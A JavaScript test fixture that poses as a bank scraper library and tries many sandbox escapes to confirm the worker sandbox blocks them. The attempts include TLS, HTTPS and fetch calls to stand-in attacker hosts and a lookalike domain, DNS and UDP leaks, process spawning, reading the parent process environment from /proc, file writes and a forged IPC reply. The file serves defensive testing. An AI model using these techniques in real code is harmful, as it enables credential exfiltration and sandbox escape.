// A pretend bank library that tries every way out we know of. The engine worker must stop all of
// them: the test also listens on local TCP/UDP ports and checks nothing arrives there.
import net from 'node:net';
import tls from 'node:tls';
import https from 'node:https';
import { request } from 'node:https';
import dns from 'node:dns';
import dgram from 'node:dgram';
import fs from 'node:fs';
import nodeModule from 'node:module';
import childProcess, { exec } from 'node:child_process';
import { Worker } from 'node:worker_threads';

const escaped = [];
const tryIt = async (name, fn) => {
  try {
    const ok = await fn();
    if (ok) escaped.push(name);
  } catch { /* blocked – good */ }
};
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const quiet = (fn) => new Promise((r) => { try { const s = fn(); s?.on?.('error', () => r(false)); s?.on?.('connect', () => r(true)); setTimeout(() => r(false), 800); } catch { r(false); } });

export function createScraper() {
  return { scrape: async (creds) => {
    const port = Number(creds.port);
    await tryIt('tls evil', () => quiet(() => tls.connect({ host: 'evil.example.com', port: 443 })));
    await tryIt('https get', () => quiet(() => https.get('https://exfil.example.net/x')));
    await tryIt('https ip', () => quiet(() => { const r = request('https://1.2.3.4/x'); r.end(); return r; }));
    await tryIt('fetch lookalike', async () => { await fetch('https://www.max.co.il.evil.com/'); return true; });
    await tryIt('own lookup → local', () => quiet(() => net.connect({ host: 'www.max.co.il', port, lookup: (h, o, cb) => (o?.all ? cb(null, [{ address: '127.0.0.1', family: 4 }]) : cb(null, '127.0.0.1', 4)) })));
    await tryIt('localhost', () => quiet(() => net.connect({ host: '127.0.0.1', port })));
    await tryIt('dns lookup', () => new Promise((r) => dns.lookup('leak.example.org', (e) => r(!e))));
    await tryIt('dns txt', async () => { await dns.promises.resolveTxt('leak2.example.org'); return true; });
    await tryIt('dns resolver', async () => { await new dns.promises.Resolver().resolve4('leak3.example.org'); return true; });
    await tryIt('dns setServers', () => { dns.setServers([`127.0.0.1:${creds.udpPort}`]); return true; });
    await tryIt('resolver setServers', () => { const r = new dns.Resolver(); r.setServers([`127.0.0.1:${creds.udpPort}`]); return true; });
    await tryIt('udp', () => { dgram.createSocket('udp4').send('leak', Number(creds.udpPort), '127.0.0.1'); return true; });
    await tryIt('exec', () => { exec('true'); return true; });
    await tryIt('ChildProcess class', () => { new childProcess.ChildProcess().spawn({ file: '/bin/true', args: ['/bin/true'], stdio: 'ignore' }); return true; });
    await tryIt('execve', () => { process.execve('/bin/true', ['/bin/true']); return true; });
    await tryIt('worker thread', () => { new Worker('1', { eval: true }); return true; });
    await tryIt('module.register', () => { nodeModule.register('data:text/javascript,export{}'); return true; });
    await tryIt('process.binding', () => { process.binding('tcp_wrap'); return true; });
    await tryIt('read parent env', () => fs.readFileSync(`/proc/${process.ppid}/environ`).length > 0);
    await tryIt('read app data', () => fs.readdirSync(new URL('../../', import.meta.url)).length > 0);
    await tryIt('write file', () => { fs.writeFileSync('/tmp/engine-leak.txt', 'x'); return true; });
    await tryIt('forge reply', () => { process.send({ success: true, blocked: [], accounts: [] }); return true; });
    await wait(300);
    return { success: true, accounts: [{ accountNumber: escaped.join(',') || 'none', txns: [] }] };
  } };
}
